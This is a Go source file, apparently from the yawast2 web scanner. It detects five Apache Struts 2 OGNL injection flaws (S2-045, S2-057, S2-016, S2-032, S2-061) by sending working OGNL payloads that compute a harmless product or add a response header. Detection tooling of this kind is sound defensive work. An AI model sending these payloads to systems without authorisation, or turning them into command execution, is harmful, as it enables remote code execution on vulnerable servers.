package apps

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"path"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Struts{}) }

const (
	ruleStrutsS2045 = "app.struts.cve-2017-5638"
	ruleStrutsS2057 = "app.struts.cve-2018-11776"
	ruleStrutsS2016 = "app.struts.cve-2013-2251"
	ruleStrutsS2061 = "app.struts.cve-2020-17530"
	ruleStrutsS2032 = "app.struts.cve-2016-3081"

	// maxStrutsURLs bounds the action URLs tried.
	maxStrutsURLs = 6
	// strutsHeader is the response header S2-045's probe adds.
	strutsHeader = "X-Yawast-Struts"
)

// Struts checks Apache Struts 2 for OGNL injections, each shown by OGNL
// computing a product the response then carries; nothing else runs:
//
//   - S2-045 (CVE-2017-5638; 2.3.5 to 2.3.31, 2.5 to 2.5.10): the
//     multipart parser puts a Content-Type it can't parse into an error
//     message it evaluates as OGNL. The probe's Content-Type adds a
//     response header holding the product.
//   - S2-057 (CVE-2018-11776; to 2.3.34, 2.5 to 2.5.16): an action
//     without a namespace, with alwaysSelectFullNamespace, takes its
//     namespace from the URL and evaluates it as OGNL in a redirect or
//     chain result. The probe puts ${a*b} where the namespace goes in the
//     site's action URLs; the redirect (or page) shows the product.
//   - S2-016 (CVE-2013-2251; 2.0.0 to 2.3.15): a "redirect:" parameter
//     prefix on any action evaluates the rest as OGNL. The probe asks an
//     action for ?redirect:%{a*b}; the redirect goes to the product.
//   - S2-032 (CVE-2016-3081; 2.3.20 to 2.3.28, with dynamic method
//     invocation on): a "method:" parameter's name is evaluated as OGNL.
//     The probe's adds a response header holding the product (its strings
//     from other parameters: the name can't hold quotes).
//   - S2-061 (CVE-2020-17530; 2.0.0 to 2.5.25, and S2-059 before it): tag
//     attributes holding %{param} evaluate the parameter's value again.
//     The probe sets the site's query parameters (and id) to %{a*b}; the
//     page carries the product.
//
// It runs where the collected pages show Java, on the target and the
// site's .action and .do URLs (a few; /index.action when the pages name
// none). Validated on 2.3.30 (S2-045), the 2.3.34 showcase with action
// chaining (S2-057), 2.3.13's example (S2-016), 2.3.28 (S2-032), 2.5.25
// (S2-061), and 2.5.26 in test/labs/struts.
type Struts struct{}

func (Struts) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.struts",
		Name: "Apache Struts 2 OGNL injection (S2-045, S2-057, S2-016, S2-032, S2-061)",
		Description: "On Java sites, sends the target and the site's .action URLs a Content-Type whose OGNL adds a " +
			"response header holding a product (S2-045), ${a*b} as the namespace of action URLs (S2-057), " +
			"?redirect:%{a*b} (S2-016), a method: parameter adding a header (S2-032), and %{a*b} as query " +
			"parameters' values (S2-061); the product in the " +
			"response shows the expression ran. Nothing else runs.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Shows(stack.Language, "java")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "struts", "java", "rce", "injection"},
		Rules:         []string{ruleStrutsS2045, ruleStrutsS2057, ruleStrutsS2016, ruleStrutsS2032, ruleStrutsS2061},
	}
}

// strutsURLs are the target and the site's action URLs.
func strutsURLs(env *engine.Env) []*url.URL {
	out := []*url.URL{env.Target}
	seen := map[string]bool{env.Target.Path: true}
	for _, ex := range pages(env) {
		u := ex.Request.URL
		p := strings.ToLower(u.Path)
		if len(out) >= maxStrutsURLs || seen[u.Path] || (!strings.HasSuffix(p, ".action") && !strings.HasSuffix(p, ".do")) {
			continue
		}
		seen[u.Path] = true
		c := *u
		c.RawQuery, c.Fragment = "", ""
		out = append(out, &c)
	}
	return out
}

func (Struts) Run(ctx context.Context, env *engine.Env) error {
	urls := strutsURLs(env)
	found45 := false
	for _, u := range urls {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if !found45 {
			found45 = s2045(ctx, env, u)
		}
	}
	var actions []*url.URL
	for _, u := range urls {
		if p := strings.ToLower(u.Path); strings.HasSuffix(p, ".action") || strings.HasSuffix(p, ".do") {
			actions = append(actions, u)
		}
	}
	for _, u := range actions { // the namespace goes before the action
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if s2057(ctx, env, u) {
			break
		}
	}
	// S2-016 needs an action; Struts' usual default when the pages name
	// none.
	if len(actions) == 0 {
		actions = []*url.URL{env.Target.ResolveReference(&url.URL{Path: "/index.action"})}
	}
	for _, u := range actions {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if s2016(ctx, env, u) {
			break
		}
	}
	for _, u := range actions {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if s2032(ctx, env, u) {
			break
		}
	}
	for _, u := range urls {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if s2061(ctx, env, u) {
			break
		}
	}
	return nil
}

// s2016 asks action u for ?redirect:%{a*b}: the redirect goes to the
// product.
func s2016(ctx context.Context, env *engine.Env, u *url.URL) bool {
	a, b := airflowFactor(), airflowFactor()
	product := strconv.FormatInt(a*b, 10)
	expr := fmt.Sprintf("%%{%d*%d}", a, b)
	probe := *u
	probe.RawQuery = "redirect:" + url.QueryEscape(expr)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, probe.String(), nil)
	if err != nil {
		return false
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return false
	}
	loc := ex.Response.Header.Get("Location")
	if !strings.HasSuffix(strings.TrimSuffix(loc, "/"), "/"+product) {
		return false
	}
	emitStruts(env, ruleStrutsS2016, ex, &probe, "redirect:", "query", "redirect:"+expr, product,
		"the redirect went to "+loc+": the redirect: prefix's OGNL computed "+product)
	return true
}

// s2032 asks action u for a method: parameter whose OGNL adds a header
// holding a product.
func s2032(ctx context.Context, env *engine.Env, u *url.URL) bool {
	a, b := airflowFactor(), airflowFactor()
	want := fmt.Sprintf("yawast-%d", a*b)
	expr := fmt.Sprintf("#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,"+
		"#res=@org.apache.struts2.ServletActionContext@getResponse(),"+
		"#res.addHeader(#parameters.yh[0],#parameters.yv[0]+(%d*%d)),1?#xx:#request.toString", a, b)
	probe := *u
	probe.RawQuery = "method:" + url.QueryEscape(expr) + "&yh=" + strutsHeader + "&yv=yawast-"
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, probe.String(), nil)
	if err != nil {
		return false
	}
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.Header.Get(strutsHeader) != want {
		return false
	}
	emitStruts(env, ruleStrutsS2032, ex, &probe, "method:", "query", "method:"+expr, want,
		"the response carried "+strutsHeader+": "+want+", which the method: parameter's OGNL computed")
	return true
}

// s2061 sets u's query parameters (the site's, for that path, and id) to
// %{a*b}: a tag attribute that evaluates its value again carries the
// product.
func s2061(ctx context.Context, env *engine.Env, u *url.URL) bool {
	names := map[string]bool{"id": true}
	for _, ex := range pages(env) {
		if ex.Request.URL.Path != u.Path {
			continue
		}
		for k := range ex.Request.URL.Query() {
			if len(names) < 6 {
				names[k] = true
			}
		}
	}
	for name := range names {
		a, b := airflowFactor(), airflowFactor()
		product := strconv.FormatInt(a*b, 10)
		expr := fmt.Sprintf("%%{%d*%d}", a, b)
		probe := *u
		probe.RawQuery = url.Values{name: {expr}}.Encode()
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, probe.String(), nil)
		if err != nil {
			return false
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		// In an attribute, computed: ="<product>".
		if !strings.Contains(string(ex.Body), `="`+product+`"`) {
			continue
		}
		emitStruts(env, ruleStrutsS2061, ex, &probe, name, "query", expr, product,
			"a tag attribute holding the parameter evaluated it again: the page carried "+product)
		return true
	}
	return false
}

// s2045 sends u a Content-Type whose OGNL adds a header with a product.
func s2045(ctx context.Context, env *engine.Env, u *url.URL) bool {
	a, b := airflowFactor(), airflowFactor()
	want := fmt.Sprintf("yawast-%d", a*b)
	ct := fmt.Sprintf("%%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('%s','yawast-'+(%d*%d))}.multipart/form-data", strutsHeader, a, b)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return false
	}
	req.Header.Set("Content-Type", ct)
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.Header.Get(strutsHeader) != want {
		return false
	}
	emitStruts(env, ruleStrutsS2045, ex, u, "Content-Type", "header", ct, want,
		"the response carried "+strutsHeader+": "+want+", which the Content-Type's OGNL computed")
	return true
}

// s2057 puts ${a*b} in u's namespace: /a/b/name.action becomes
// /${a*b}/name.action (the action without a namespace).
func s2057(ctx context.Context, env *engine.Env, u *url.URL) bool {
	a, b := airflowFactor(), airflowFactor()
	product := strconv.FormatInt(a*b, 10)
	probe := *u
	expr := fmt.Sprintf("${%d*%d}", a, b)
	probe.Path = "/" + expr + "/" + path.Base(u.Path)
	probe.RawPath = "/" + url.PathEscape(expr) + "/" + path.Base(u.Path)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, probe.String(), nil)
	if err != nil {
		return false
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return false
	}
	loc := ex.Response.Header.Get("Location")
	if !strings.Contains(loc, "/"+product+"/") {
		return false
	}
	emitStruts(env, ruleStrutsS2057, ex, &probe, "namespace", "path", expr, product,
		"the redirect went to "+loc+": the namespace's OGNL computed "+product)
	return true
}

func emitStruts(env *engine.Env, rule string, ex *httpx.Exchange, u *url.URL, param, in, payload, highlight, how string) {
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = highlight
	ev.Data = map[string]string{"shown": how}
	env.Emit(finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u.String(), Method: http.MethodGet, Parameter: param, ParameterIn: in},
		Evidence: ev})
}
